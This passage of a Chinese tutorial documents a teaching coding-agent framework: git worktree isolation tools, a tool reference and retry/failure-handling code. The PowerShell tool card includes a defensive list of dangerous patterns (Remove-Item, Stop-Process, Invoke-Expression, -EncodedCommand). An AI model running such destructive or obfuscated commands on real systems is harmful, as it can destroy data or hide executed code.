**Worktree 是 Git 的轻量级分支隔离机制** — 每个 worktree 有独立的 working directory，共享同一个 .git 仓库。Agent 在 worktree 中做的所有文件操作都不会影响主工作区，可以安全地并行实验、同时处理多个任务。

---

#### Git 前置知识（零基础）

worktree 依赖 git，先搞懂 git 基础。

**1. git 是什么**

git 是你电脑上的**本地版本控制工具**，记录代码的每次改动，可以随时回退到任意历史版本。它和 GitHub 完全无关——`git init` 之后你就有版本控制了，不需要联网，不需要上传任何东西。

**2. git 的三个区域**

```
工作区          --git add-->    暂存区          --git commit-->    仓库
（你看到的文件）                （这次要提交的）                  （永久历史快照）
```

- **工作区**：你正在编辑的文件，就是磁盘上的普通文件
- **暂存区**：你决定"这次提交要包含哪些改动"的中间站
- **仓库**：`git commit` 后，改动被永久记录成一个历史版本

为什么要有暂存区？因为你可以改 5 个文件，但只提交其中 3 个——先 `git add` 那 3 个，再 `commit`，另外 2 个留到下次。

**3. 文件颜色是什么意思（VS Code 里的 git 状态）**

这是你现在最困惑的。VS Code 左侧文件树里，文件名旁边会有字母和颜色：

| 颜色/字母 | 含义 | 发生了什么 |
|-----------|------|-----------|
| 🟢 **U**（绿色） | untracked 未跟踪 | 新文件，git 还不认识它，没提交过 |
| 🟡 **M**（黄色） | modified 已修改 | 这个文件之前提交过，现在你改了它 |
| 🔴 **D**（红色） | deleted 已删除 | 这个文件被删掉了 |
| ⚪ 无标记 | 干净 | 文件和上次提交时一模一样 |
| 灰色 | 被忽略 | 在 `.gitignore` 里，git 不管它 |

举个例子：

```
你新建了 demo.py          → 文件名是绿色的 U（git 不认识）
git add demo.py           → 变成绿色的 A（added，已加入暂存）
git commit                → 变白，干净了

你改了 main.py            → main.py 变黄色 M（改动了已跟踪文件）
git commit                → 变白，干净了
```

**4. 基本命令**

```bash
git init                  # 把当前目录变成 git 仓库（只做一次）
git status                # 看哪些文件改了、哪些没提交
git add 文件名            # 把文件加入暂存区
git add -A                # 把所有改动加入暂存区
git commit -m "说明"      # 提交，形成历史版本
git log --oneline         # 看提交历史
```

**5. 分支**

```
master（主分支）:  版本1 --- 版本2 --- 版本3
                                     \
worktree/demo-sprint（新分支）:         \--- 修复 bug
```

每个分支是一条独立的开发线。你在 `worktree/demo-sprint` 分支上改东西，`master` 分支一点不受影响。改完了用 `git merge` 把分支合回 master。

```bash
git branch              # 列出所有分支（当前分支前有 *）
git branch 分支名       # 新建分支
git checkout 分支名     # 切换到某个分支
git merge 分支名        # 把某分支合并到当前分支
```

**6. 为什么 worktree 需要 git**

worktree 做的三件事，全靠 git 提供：

```
1. 复制代码到隔离目录   → git worktree add（git 把仓库检出到新目录）
2. 两边独立改，互不影响 → 靠分支隔离
3. 改完合并回来         → git merge
```

如果项目不是 git 仓库，`git worktree add` 直接报错——因为"复制 + 隔离 + 合并"这套能力是 git 的，不是 worktree 自己写的。

---

#### 两个层面的实现

| 层面 | 文件 | 干什么 |
|------|------|--------|
| **工具层** | [tools/worktree_tools.py](tools/worktree_tools.py) | LLM 可调用的 EnterWorktree / ExitWorktree 工具 |
| **底层** | [utils/worktree.py](utils/worktree.py) | git worktree add/remove、分支命名、变更检测 |

---

#### 第 1 步：底层 git 操作

[utils/worktree.py](utils/worktree.py) — WorktreeSession + 四个核心函数：

```python
@dataclass
class WorktreeSession:                 # utils/worktree.py:32-40
    session_id: str
    worktree_path: str                 # worktree 在磁盘上的绝对路径
    worktree_branch: str = ""          # 对应的 git 分支名
    original_cwd: str = ""             # 进入前的工作目录（Exit 时切回去）
    original_head_commit: str = ""     # 进入时的 HEAD（Exit 安全检查用）
    tmux_session_name: str = ""

# 模块级状态 —— 一次只能有一个活跃 worktree
_current_worktree_session: Optional[WorktreeSession] = None

async def create_worktree_for_session(session_id: str, slug: str) -> WorktreeSession:
    validate_worktree_slug(slug)                      # 非法直接抛 ValueError
    cwd = os.getcwd()                                 # ← 注意：用的是 cwd，不是 context

    rc, current_branch, _ = await _run_git(["rev-parse", "--abbrev-ref", "HEAD"])
    base_branch = current_branch if rc == 0 else "main"   # 从**当前分支**开叉
    worktree_branch = f"worktree/{slug}"                  # 分支名固定这个前缀

    await _run_git(["worktree", "add", "-b", worktree_branch,
                    worktree_path, base_branch], cwd=main_root)
```

三个容易记错的点：

| | 实际是 | 不是 |
|---|---|---|
| 分支名 | `worktree/{slug}` | ~~`claude-worktree-{name}`~~ |
| 基准 | **当前分支**（`rev-parse --abbrev-ref HEAD`） | ~~可选 `base_ref="fresh"/"head"`~~，没有这个参数 |
| 目录基准 | `os.getcwd()` | ~~`context.working_dir`~~ |

`validate_worktree_slug()` 校验失败时**抛 `ValueError`**，不是返回 bool。slug 撞名时会自动追加随机后缀避让。

---

#### 第 2 步：EnterWorktree — 创建并切换

[tools/worktree_tools.py](tools/worktree_tools.py) — EnterWorktreeTool.call()：

工具有 **两种模式**，`name` 建新的，`path` 切到已有的：

```python
class EnterWorktreeTool(Tool):
    async def call(self, input_data, context):
        if get_current_worktree_session() is not None:
            return ToolResult("Error: Already in a worktree session. "
                              "Use ExitWorktree to leave first.", is_error=True)

        # ━━ path 模式：切到已存在的 worktree ━━
        if input_data.get("path"):
            target_path = input_data["path"]
            # 必须出现在 git worktree list 里 —— 防止被切到仓库外的任意目录
            if target_path not in worktree_paths_from_git_list():
                return ToolResult(f"Error: {target_path} is not a registered "
                                  "worktree of this repository.", is_error=True)
            os.chdir(target_path)
            return ToolResult(f"Switched to existing worktree at {target_path}.")

        # ━━ name 模式：创建新 worktree ━━
        slug = input_data.get("name") or _generate_random_slug()
        session = await create_worktree_for_session(
            session_id=getattr(context, "session_id", "unknown"), slug=slug)
        return ToolResult(f"Created worktree at {session.worktree_path} "
                          f"on branch {session.worktree_branch}. ...")
```

三个设计点：

- **一次只能进一个**。`_current_worktree_session` 是模块级单例，已在 worktree 里再调 EnterWorktree 直接报错。这也意味着 worktree **不适合给多个子 Agent 做并行隔离**——它是"当前会话切过去"，不是"每个 Agent 一份"。
- **`path` 模式要过 `git worktree list` 校验**。否则这个工具就成了任意 `os.chdir`，能把会话切到仓库外面去。
- **切换靠 `os.chdir()`，不是改 `context.working_dir`**。下面第 3 步会说这个区别为什么重要。

---

#### 第 3 步：在 worktree 中工作 —— 完全隔离

隔离靠的是**四样东西一起切**，缺一样就是半隔离。切换的唯一入口是 `switch_session_dir()`（[tools/worktree_tools.py](tools/worktree_tools.py)）：

```python
def switch_session_dir(context, new_dir):
    os.chdir(new_dir)                    # ① 进程 cwd —— Bash 子进程继承它
    context.working_dir = new_dir        # ② 文件工具解析相对路径的基准
    init_mailbox(new_dir)                # ③ mailbox 是模块级单例，得按新目录重建
    # ④ .tasks / teams 各自读 context.working_dir，跟着 ② 一起生效
```

**为什么必须四样一起？** 只 `os.chdir` 而不改 `context.working_dir`，会出现最坏的一种状态：Bash 在隔离区里跑，而 Read/Write/Edit 仍然在主目录上操作。Agent 以为自己在隔离区干活，每一笔改动却落在主目录上——**这比没有隔离功能更危险**，因为用户以为有保护。

这个 bug 真实存在过，是第 18 章的集成 benchmark 抓出来的：单元测试全绿（worktree 建得对、chdir 也对），但没有任何测试断言过"改动落在哪个目录"。

第 17 章演示的真实结果：

```
主目录      E:\xqtd\demo-project-a\src\main.py         → PORT = 8080
隔离区      ...\.claude\worktrees\demo-sprint\src\main.py → PORT = 9999
```

同一个文件路径，两份内容，互不影响。worktree 内的 git 操作也只影响它自己的分支——提交进 `worktree/demo-sprint`，主分支纹丝不动。

> ⚠️ **仍有一处未收口**：`create_worktree_for_session()` 决定"在哪里建 worktree"时用的是 `os.getcwd()`（[utils/worktree.py:139](utils/worktree.py#L139)），不是 `context.working_dir`。所以如果调用方设了 `config.working_dir` 却没先 `os.chdir` 过去，隔离区会建到**进程真实 cwd** 下面。
>
> 第 17 章的演示脚本因此必须先 `os.chdir(DEMO_DIR)`——早期版本没做，隔离区就建到了 mini-agent 自己的源码树里。
>
> 彻底的修法是给 `create_worktree_for_session` 加一个 base_dir 参数，由调用方传 `context.working_dir`。

---

#### 第 4 步：ExitWorktree — 保留或删除

```python
class ExitWorktreeTool(Tool):
    async def call(self, input_data, context):
        action = input_data["action"]       # "keep" | "remove"
        session = context.extra.get("worktree_session")

        if action == "keep":
            keep_worktree(session)
            # branch 保留，worktree 目录保留
            # 用户可以后续 cd 进去继续工作

        elif action == "remove":
            # 安全检查：有未提交变更时需要 discard_changes: true 确认
            if _has_uncommitted_changes(session):
                if not input_data.get("discard_changes"):
                    return ToolResult(content="Worktree has uncommitted changes. "
                                              "Pass discard_changes: true to force remove.",
                                      is_error=True)

            cleanup_worktree(session)
            # git worktree remove + git branch -D

        # 切回原始目录
        os.chdir(session.original_dir)
        context.working_dir = session.original_dir

        return ToolResult(content=f"Exited worktree ({action}).")
```

---

#### 完整工作流

```
Turn 1: LLM 调 EnterWorktree(name="fix-bug-123")
        → git worktree add -b worktree/fix-bug-123 .claude/worktrees/fix-bug-123 <当前分支>
        → cwd 切换到 worktree 目录

Turn 2-5: LLM 在 worktree 中工作
        → Edit src/main.py, Write new_feature.py, Bash "python -m pytest"
        → 所有改动在 worktree 分支上，主分支不受影响

Turn 6: 用户说 "这个方向不对，重来"
        → LLM 调 ExitWorktree(action="remove", discard_changes=True)
        → git worktree remove + git branch -D
        → cwd 切回原始目录

        # 或者用户说 "干得好，保留这个"
        → LLM 调 ExitWorktree(action="keep")
        → branch 和 worktree 保留，用户可以手动合并
```

#### 运行时场景：Agent 用 worktree 完成任务

worktree 不是开发者手动敲命令用的，是 **Agent 在运行时通过工具自动调用**的。完整流程：

下面是第 17 章综合演示第 6 阶段的真实过程（演示项目 `demo-project-a`）：

```
第 1 轮 — 开隔离区:
  → EnterWorktree(name="demo-sprint")
  → create_worktree_for_session(slug="demo-sprint")
  → git worktree add -b worktree/demo-sprint .claude/worktrees/demo-sprint <当前分支>
  → os.chdir 到 .claude/worktrees/demo-sprint/

  真实返回:
  Created worktree at ...\demo-project-a\.claude/worktrees\demo-sprint
  on branch worktree/demo-sprint. The session is now working in the worktree.

第 2 轮 — 在隔离区里改代码:
  → 隔离区 src/main.py 改成 PORT = 9999 / API_KEY = "sk-fixed-in-worktree"

  此刻两份文件的真实内容:
  隔离区  ...\worktrees\demo-sprint\src\main.py  →  PORT = 9999
  主目录  ...\demo-project-a\src\main.py         →  PORT = 8080   ← 第 2 章改出来的，没被动过

第 3 轮 — 退出，保留成果:
  → ExitWorktree(action="keep")
  → os.chdir 切回主目录

  真实返回:
  Exited worktree. Your work is preserved at ...\worktrees\demo-sprint
  on branch worktree/demo-sprint. Session is now back in ...\demo-project-a.
```

**关键：这是 LLM 驱动的，不是开发者驱动的。** 用户只说"修一下 bug"，LLM 自己判断"需要隔离"，自己调 `EnterWorktree` 工具，框架自动执行 `git worktree add`，然后 LLM 在隔离区里 Read/Edit 修代码。整个过程用户看不到任何 git 命令。

---

#### 隔离区里发生了什么（文件从哪来）

**前提：项目已经是 git 仓库**（`git init` + 首次 commit）。worktree 是 git 功能，所以必须先有仓库。

执行 `EnterWorktree(name="demo-sprint")` 后，演示项目的真实状态：

```
$ git worktree list
E:/xqtd/demo-project-a                                 <sha> [master]
E:/xqtd/demo-project-a/.claude/worktrees/demo-sprint   <sha> [worktree/demo-sprint]

$ git branch
* master
+ worktree/demo-sprint
```

**worktree 目录里的文件分两类：**

```
.claude/worktrees/demo-sprint/
├── README.md          ← 第 1 类：git 自动检出（仓库里已有的文件）
├── settings.json      ← 第 1 类
├── src/main.py        ← 第 1 类，进去后被改成 PORT = 9999
└── .claude/
    ├── mailbox/       ← 第 2 类：Agent 通信数据（在 worktree 里！）
    ├── .tasks/        ← 第 2 类：任务文件（在 worktree 里！）
    └── teams/         ← 第 2 类：团队配置（在 worktree 里！）
```

**第 1 类：git 自动检出。** `git worktree add` 把基准分支的所有文件完整检出到 worktree 目录。你不用管拷哪些文件——git 整个仓库都搬过去。演示里就是 `README.md` / `settings.json` / `src/main.py` 三个文件。

**第 2 类：运行时协调数据。** mailbox（Agent 通信）、`.tasks`（任务）、teams（团队）是 Agent 干活时产生的数据。

**它们跟随 worktree 切换**——`switch_session_dir()` 把三者一起带进隔离区：

| | 目录怎么定的 | `EnterWorktree` 后 |
|---|---|---|
| mailbox | 模块级单例，切换时 `init_mailbox(new_dir)` 重建 | → 隔离区 |
| `.tasks` | `TaskList(context.working_dir or 构造时的 project_dir)` | → 隔离区 |
| teams | `_get_teams_dir(context.working_dir)` | → 隔离区 |

于是「隔离区 = 一个完整的工作区」这个模型才成立：项目文件、Agent 通信、任务队列、团队配置全在里面，干完活整个目录删掉，主目录一点痕迹都没有。

> **代价**：进了隔离区的 Agent 用的是隔离区的 mailbox，和外面的 Agent 不在同一个信箱里。所以整个团队要么都在隔离区里工作（`demo_full_workflow.py` 就是这么做的：先建 worktree，再在里面 spawn 队友），要么都在外面——不要一半一半。

```
主目录 .claude/           worktree .claude/
├── agents/    ← 配置      ├── agents/    ← git 检出
├── hooks/     ← 配置      ├── hooks/     ← git 检出
├── skills/    ← 配置      ├── skills/    ← git 检出
├── worktrees/ ← 入口      ├── mailbox/   ← 运行时数据 ✅
                          ├── .tasks/    ← 运行时数据 ✅
                          └── teams/     ← 运行时数据 ✅
```

> **关键：主目录永远干净。** 配置类文件（agents/hooks/skills）在主目录，运行时数据（mailbox/tasks/teams）在 worktree 里。Agent 干完活，整个 worktree 目录（含它的 mailbox/tasks/teams）可以一起删掉，主目录不受任何影响。

**Agent 干完活后：**

```
主目录（master 分支）:            src/main.py 仍是 PORT = 8080，什么都没变
worktree（worktree/demo-sprint）:  src/main.py 是 PORT = 9999 + 完整的 mailbox/tasks/teams
```

---

#### 完整的 git 流程

```
1. 主仓库: master 分支，代码干净
2. LLM 调 EnterWorktree → git worktree add → 检出副本 + 开新分支 worktree/demo-sprint
3. LLM 在 worktree 里修 bug → 改动都在 worktree/demo-sprint 分支
4. 用户满意 → git merge worktree/demo-sprint（合回 master）
   用户不满意 → git worktree remove + git branch -D（全删，master 无影响）
```

> **核心价值：** master 分支从头到尾纹丝不动。Agent 修 bug、跑测试、改文件，全在 worktree 副本里。改坏了 `git worktree remove` 删掉，什么都没发生过。改对了 `git merge` 合回主分支。隔离 = 让 Agent 随便折腾，不影响你稳定的代码。

---

#### Worktree + Agent 协作

Worktree 与 Agent 工具天然配合：子 agent 可以在独立的 worktree 中运行，完全隔离。

```
Leader Agent:
  Turn 1: EnterWorktree(name="agent-task-1") → 进入隔离区
  Turn 2: Agent(description="实现 feature X", prompt="写 feature_x.py")
          → 子 agent 的所有文件操作都在 worktree 中
          → 子 agent 完成 → 返回结果
  Turn 3: ExitWorktree(action="keep") → 保留 worktree

  Turn 4: EnterWorktree(name="agent-task-2") → 进入另一个隔离区
  Turn 5: Agent(description="实现 feature Y", prompt="写 feature_y.py")
          → 子 agent 的文件操作在另一个 worktree 中，完全独立

# 两个 worktree 并行存在，互不干扰
```

> **关键设计：worktree 不是子 agent 自动创建的。** 如果每个 Agent task 都自动创建 worktree，磁盘和 git 元数据会快速增长。LLM 在需要隔离时手动调 EnterWorktree，不需要时直接在当前目录工作。



---
---

### 14. Tool Reference — 独立工具速查 ⭐⭐⭐

以下工具在前面的章节中没有独立讲解，这里用参考卡片格式列出每个工具的功能、关键实现细节和使用场景。

---

#### Read / Glob / Grep — 文件系统三件套

| | Read | Glob | Grep |
|---|---|---|---|
| **文件** | [tools/read_tool.py](tools/read_tool.py) | [tools/glob_tool.py](tools/glob_tool.py) | [tools/grep_tool.py](tools/grep_tool.py) |
| **功能** | 读取文件内容（支持 offset/limit 分页） | 通配符匹配文件名 | 正则搜索文件内容 |
| **默认并发安全** | ✅ | ✅ | ✅ |
| **关键实现** | `open(file, encoding='utf-8')` + 行号 | `pathlib.Path.glob(pattern)` | `re` + 命令行风格的 `-A/-B/-C` 上下文 |

> 这三个是 Agent 使用频率最高的工具。它们都是并发安全的（纯读操作），可以在一个 turn 中并行调用多个。Prompt Builder 中明确提示 LLM：用 Read 代替 `cat`，用 Grep 代替 `grep`，用 Glob 代替 `find`。

---

#### BashTool — Shell 命令执行

[tools/bash_tool.py](tools/bash_tool.py)

**关键实现：**
```python
async def call(self, input_data, context):
    proc = await asyncio.create_subprocess_shell(
        command, stdout=PIPE, stderr=PIPE, cwd=cwd
    )
    stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=timeout_ms)
    # Windows: 输出用 sys.getdefaultencoding() 解码（通常是 GBK）
```

**安全特性：** `is_read_only()` 检查命令前缀白名单（`ls`, `cat`, `git status`, `echo`...），只读命令可以被 Permission System 自动放行。非只读命令走完整的 Permission 检查链。

**终端捕获集成：** 命令执行后自动调用 `record_command()` 将输出记录到 TerminalCapture 历史中。

---

#### PowerShellTool — Windows PowerShell

[tools/powershell_tool.py](tools/powershell_tool.py)

**关键实现：**
- 只读 cmdlet 白名单：`Get-Content`, `Get-ChildItem`, `Get-Process`...
- 危险模式检测：`Remove-Item`, `Stop-Process`, `Invoke-Expression`, `-EncodedCommand`
- 安全关注模式：`$()`, `@{`, `=`, `{`, `}`, `.Invoke(`

> PowerShellTool 只在 Windows 上可用。非 Windows 平台调用时直接返回错误。

---

#### TodoWrite — 会话任务清单

[tools/todo_tool.py](tools/todo_tool.py)

**功能：** LLM 维护一个结构化的任务清单，跟踪当前会话中的工作进度。

```python
class TodoWriteTool(Tool):
    def input_schema(self):
        return {
            "type": "object",
            "properties": {
                "todos": {
                    "type": "array",
                    "items": {
                        "properties": {
                            "content": {"type": "string"},
                            "status": {"enum": ["pending", "in_progress", "completed"]},
                            "activeForm": {"type": "string"},
                        }
                    }
                }
            }
        }
```

**与 Session 的集成：** SessionResume 从 transcript JSONL 中倒着扫，提取最后一次 TodoWrite 调用，恢复任务进度。用户 `/resume` 后能看到上次的任务清单。

---

#### WebFetch / WebSearch — 网络访问

[tools/web_tools.py](tools/web_tools.py)

| | WebFetch | WebSearch |
|---|---|---|
| **功能** | 抓取 URL 内容转 Markdown | DuckDuckGo 网页搜索 |
| **实现** | `urllib.request` + HTML → Markdown 转换 | DuckDuckGo 即时回答 API |

> WebFetch 结果被缓存 15 分钟。跨 host 的重定向会返回给 LLM 而不是自动跟随。

---

#### AskUserQuestion — 交互式提问

[tools/ask_tool.py](tools/ask_tool.py)

**功能：** 当 LLM 遇到需要用户决策的问题时，用这个工具向用户展示多选题。

```python
class AskUserQuestionTool(Tool):
    def input_schema(self):
        return {
            "properties": {
                "questions": {
                    "type": "array",
                    "items": {
                        "properties": {
                            "question": {"type": "string"},
                            "header": {"type": "string"},   # 12 字符内的标签
                            "options": {"type": "array", "minItems": 2, "maxItems": 4},
                            "multiSelect": {"type": "boolean"},
                        }
                    }
                }
            }
        }
```

> 每个问题最多 4 个选项。支持单选和多选。用户始终可以选择 "Other" 输入自定义回复。

---

#### EnterPlanMode / ExitPlanMode — 计划模式

[tools/plan_tools.py](tools/plan_tools.py)

**功能：** LLM 进入计划模式后，Permission System 拒绝所有非只读工具（只允许 Read/Glob/Grep/WebFetch 等）。LLM 只能读代码、写计划，不能改代码。用户批准计划后，ExitPlanMode 退出计划模式，工具限制解除。

**与 VerifyPlanExecution 的配合：** 计划执行完毕后，LLM 调 VerifyPlanExecution 对比计划文件和 git diff，验证所有计划中的文件变更都已完成。

---

#### NotebookEdit — Jupyter 笔记本编辑

[tools/notebook_tool.py](tools/notebook_tool.py)

**功能：** 编辑 Jupyter .ipynb 文件的单个 cell（替换/插入/删除）。支持 `code` 和 `markdown` 两种 cell 类型。

---

#### Brief — 会话摘要上传

[tools/brief_tool.py](tools/brief_tool.py)

**功能：** 上传对话上下文生成摘要/简报。简约实现——接收内容字符串，返回格式化的 Markdown 摘要。

---

#### TerminalCapture — 终端历史回放

[tools/terminal_capture.py](tools/terminal_capture.py)

**功能：** 回顾最近执行的 shell 命令的输出，不需要重新执行命令。

- `count` 参数：显示最近 N 条（默认 5，最大 20）
- `filter` 参数：按命令关键词过滤
- `format` 参数：`summary`（命令 + 退出码 + 前 200 字符）/ `full`（完整输出）

**历史注入：** BashTool 和 PowerShellTool 执行命令后自动调用 `record_command(command, cwd, exit_code, stdout, stderr)` 写入全局 `_command_history` 列表。

---

#### VerifyPlanExecution — 计划验证

[tools/verify_plan.py](tools/verify_plan.py)

**功能：** 对比 plan 文件（`.claude/plans/*.md`）中的预期文件变更与 `git diff` 的实际变更，生成验证报告。

```python
async def call(self, input_data, context):
    # 1. 找到最新 plan 文件
    plan_file = _find_latest_plan(working_dir)
    # 2. 解析 plan 中的预期文件列表（正则提取 markdown 链接 + file:line 引用）
    expected_files = _parse_plan_files(plan_content)
    # 3. 获取 git diff --stat 的实际变更文件
    diff_info = await _get_git_diff(working_dir)
    # 4. 逐文件对比 → 生成报告（completed / incomplete / unexpected）
```

> `strict` 模式：计划外的文件变更也标记为失败。非 strict 模式：额外的变更只是列出，不算失败。

---

#### ToolSearch — 延迟工具发现

[tools/tool_search.py](tools/tool_search.py) — 详见第 13 章 MCP 协议。支持 `select:<name>` 直接选择和关键词搜索两种模式，CamelCase 拆分 + MCP 前缀解析 + 多维度评分。


---

### 16. Failure Handling — Agent 崩不掉的五道闸 ⭐⭐⭐⭐⭐

**第 16 步：`retry.py` 挡住 API 抖动 → `loop.py` 轮次上限挡住死循环 → 空响应检测挡住静默退出 → `_validate_tool_input()` 挡住非法参数 → `request_abort()` 让用户随时喊停**

所属文件：`agent/retry.py` — `should_retry()` / `get_retry_delay()` / `with_retry()`
        `agent/loop.py` — `_call_llm()` / `_run_loop()` 的三处闸门 / `_validate_tool_input()` / `request_abort()`
        `main.py` — Ctrl+C → `loop.request_abort()`
        `test_resilience.py` — 六组回归测试

#### 一句话定义

**Agent 是长跑选手，不是短跑选手。** 一次任务要跑几十轮 LLM 调用、上百次工具执行，任何一环抛出未捕获异常，前面所有进度就白费了。失败处理的目标不是"永不出错"，而是**让每一类错误都有一个明确的、不中断整个会话的去处**。

---

#### 失败处理的两个方向：回填 vs 兜住

先建立一个直觉，后面所有设计都从这里推出来：

```
                       ┌─ 模型能自己修的错 ──→ 回填给模型（is_error=True）
   出错了              │     文件不存在、参数写错、命令返回非零、权限被拒
      │                │     → 模型看到错误消息，下一轮换个写法重试
      ├────────────────┤
                       │
                       └─ 模型修不了的错 ────→ 框架自己兜住（不抛给上层）
                             网络断了、限流了、模型返回空、循环停不下来
                             → 重试 / 降级 / 停止，用户看到明确提示
```

**回填**这条路 mini-agent 一直做得不错——工具层的异常全部转成 `ToolResult(is_error=True)` 送回模型。真正的缺口在**兜住**这条路：以前 `_call_llm()` 是裸调用，一次网络抖动就把整个会话炸掉。

---

#### 第 1 步：`retry.py` — API 抖动不该炸掉会话

[agent/retry.py:35-77](agent/retry.py#L35-L77) —— 先分类，再决定要不要重试：

```python
def should_retry(err):
    if isinstance(err, (APIConnectionError, APITimeoutError)):
        return True                 # 网络抖动、keep-alive socket 失效
    status = getattr(err, "status_code", None)
    if status == 429:  return True  # 429 问得太快，被限流了，服务端会给 retry-after
    if status in (408, 409): return True#408 等太久了，超时，409 状态冲突（比如同时改同一份东西）
    return status >= 500            # 5xx 服务端错误
    # 400/401/403/404 → False：重试 10 次也不会变好，400 请求本身写错（参数格式不对、缺字段）；401 没给凭证 / 没登录；403 有凭证但没权限；404 要找的东西不存在
```

> 这个分类是重点。**不可重试的错误必须立刻抛出**——对一个 400 参数错误退避 10 次，只是把一个 1 秒的失败拖成3分钟的失败。

[agent/retry.py:79-92](agent/retry.py#L79-L92) —— 退避时间怎么算：

```python
def get_retry_delay(attempt, err):
    retry_after = _get_retry_after(err)      # 1. 服务端说等多久，就等多久
    if retry_after is not None:
        return retry_after

    delay = min(0.5 * (2 ** (attempt - 1)), 32.0)   # 2. 指数退避每次失败后等得更久 0.5→1→2→4...→32s
    return delay * (1 + random.random() * 0.25)     # 3. 叠加 25% 随机抖动
```

三层，每层都有存在理由：

| 层 | 作用 | 不做会怎样 |
|---|---|---|
| 服从 `retry-after` | 服务端最清楚什么时候恢复 | 你猜的时间比它给的更差 |
| 指数退避 | 服务端过载时给它喘息 | 定间隔重试等于持续加压 |
| 随机抖动 | 打散重试时刻 | 多个 agent 同时被限流 → 同时重试 → 再次同时被限流 |

第三条最容易被忽略：**没有抖动，N 个 agent 会像节拍器一样步调一致地砸同一个尖峰**。

[agent/retry.py:94-118](agent/retry.py#L94-L118) —— 包装器本体只有十几行：

```python
async def with_retry(fn, max_retries=10, on_retry=None):
    attempt = 0
    while True:
        try:
            return await fn()            # fn 是无参 async 工厂，每次重新调用
        except Exception as err:
            attempt += 1
            if attempt > max_retries or not should_retry(err):
                raise                    # 抛出去，交给上层决定降级还是报错
            await asyncio.sleep(get_retry_delay(attempt, err))
```

---

#### 第 2 步：`_call_llm()` 接上重试，调用处再兜一层

[agent/loop.py:657-687](agent/loop.py#L657-L687)：

```python
async def _call_llm(self, system_prompt, messages, tools):
    def _note(attempt, delay, err):
        print(f"\n[API {type(err).__name__}] {err} —— 第 {attempt}/10 次重试，{delay:.1f}s 后")

    return await with_retry(
        lambda: self.client.messages.create(...),   # ← 传工厂，不是传 coroutine
        on_retry=_note,
    )
```

> 注意传的是 `lambda`。Python 的 coroutine 对象只能 await 一次，直接传 `client.messages.create(...)` 的结果，第二次重试会报 `cannot reuse already awaited coroutine`。

[agent/loop.py:307-318](agent/loop.py#L307-L318) —— 重试耗尽之后还有一层：

```python
try:
    response = await self._call_llm(...)
except Exception as e:
    # 重试已耗尽，或错误本身不可重试（400/401/404）。
    # 关键：不让异常穿透 _run_loop —— 否则整个会话崩掉，
    # 而此刻 transcript 里的进度是完整的，用户应该能 /resume。
    yield f"\n[API call failed: {type(e).__name__}: {e}]\n"
    return
```

**为什么"崩溃"和"优雅退出"差别这么大？** 因为第 8 章的 transcript 是每轮追加落盘的。优雅退出时会话记录完整，用户 `/resume` 就能接着跑；异常穿透则整个 Python 进程栈被打断，用户只看到一堆 traceback。同样是失败，一个能续，一个不能。

---

#### 第 3 步：轮次上限 —— 死循环的最后一道闸

[agent/loop.py:211-217](agent/loop.py#L211-L217)：

```python
if turn > self.config.max_turns:            # 默认 50，可用 MAX_TURNS 环境变量覆盖
    yield f"\n[Max turns reached ({self.config.max_turns}), stopping]\n"
    return
```

模型陷进"读文件 → 编辑 → 读同一个文件 → 又编辑"的循环时，它自己是不会停的——每一轮在它看来都是合理的下一步。没有这道闸，唯一的止损手段是用户看着 token 烧完然后 Ctrl+C。

**autonomous 模式的特殊处理**：常驻 agent 一辈子只能跑 50 轮显然不对。所以计数在认领新任务或收到新消息时重置（[agent/loop.py:387](agent/loop.py#L387)、[agent/loop.py:403](agent/loop.py#L403)）：

```python
if available:
    idle_cycles = 0
    state.turn_count = 1        # 新任务 → 重置轮次预算
```

语义因此变成"**每个任务最多 50 轮**"，而不是"这个进程最多 50 轮"。

> 参考原型 cc-haha 在 maxTurns 之外还有三道：花费上限 `maxBudgetUsd`、token 收益递减检测（连续 3 轮 token 增量 < 500 判定原地打转）、autocompact 连续失败 3 次熔断。有意思的是**它同样没有"连续调用同一工具"的显式循环检测**——靠这四道防线兜住。

---

#### 第 4 步：空响应 —— 沉默不等于完成

这是最隐蔽的一个 bug。原来的判断是：

```python
if not tool_uses:
    return        # 没有工具调用 → 任务完成
```

但"没有工具调用"有两种完全不同的情况：

| 情况 | `text_content` | 含义 |
|---|---|---|
| 模型说"改好了" | 有内容 | ✅ 真的完成了 |
| 模型返回空 content / 只有 thinking 块 | 空 | ❌ 出问题了，但被当成完成 |

第二种情况下用户看到的是 **agent 一声不吭就结束了**，还以为任务做完了。

[agent/loop.py:332-352](agent/loop.py#L332-L352) 的修法：

```python
if not tool_uses and not text_content.strip():
    state.empty_response_count += 1
    if state.empty_response_count >= MAX_EMPTY_RESPONSES:      # 3 次
        yield f"\n[Error: model returned {MAX_EMPTY_RESPONSES} empty responses, stopping]\n"
        return
    yield f"\n[Empty response, retrying ({state.empty_response_count}/3)]\n"
    # 注意不把空 assistant 消息写进上下文 —— 空 content 会让下一次 API 调用直接 400
    context.messages.append({
        "role": "user",
        "content": "[System] Your last response was empty. Continue with the task, "
                   "or state explicitly that it is complete.",
    })
    continue

state.empty_response_count = 0    # 正常响应 → 清零，只惩罚"连续"空响应
```

两个容易踩的坑：

1. **不能把空的 assistant 消息追加进上下文**。Anthropic API 要求每条消息 content 非空，塞进去下一轮直接 400——错误处理代码自己制造了新错误。
2. **必须是"连续"计数**。正常响应后清零，否则一次长会话里零散出现的 3 次空响应会误杀。

---

#### 第 5 步：参数校验，在调用工具时进行
模型漏传必填参数时，以前的路径是：

```
tool_use.input = {}  →  BashTool 里 input_data["command"]  →  KeyError: 'command'
                     →  最外层 except  →  "Tool execution error: 'command'"
                     →  模型：???  →  原样重试同一个非法调用
```

`Tool` 基类一直有 `validate_input()`（[tools/base.py:113](tools/base.py#L113)），`input_schema()` 里也声明了 `required`，但 `_execute_tool()` **从来没调用过它们**——校验链是断的。

[agent/loop.py:769-800](agent/loop.py#L769-L800) 把它接上：

```python
async def _validate_tool_input(self, tool, input_data, context):
    schema = tool.input_schema() or {}

    # 1. required 字段缺失 —— 单独处理，错误消息里带上可用参数列表
    missing = [f for f in schema.get("required", []) if f not in input_data]
    if missing:
        return (f"missing required parameter(s): {', '.join(missing)}. "
                f"{tool.name} accepts: {', '.join(schema.get('properties', {}).keys())}")

    # 2. jsonschema 全量校验 —— 类型type: string、格式30s还是30、数值范围、枚举值gender = ["男", "女"]不能写直升机
    try:
        jsonschema.validate(input_data, schema)#拿模型提交的参数，和工具说明书对一下。比如command 应该是 string但是你给的是 number
    except jsonschema.ValidationError as e:
        field = ".".join(str(p) for p in e.absolute_path) or "(root)"#寻找哪一个参数有问题
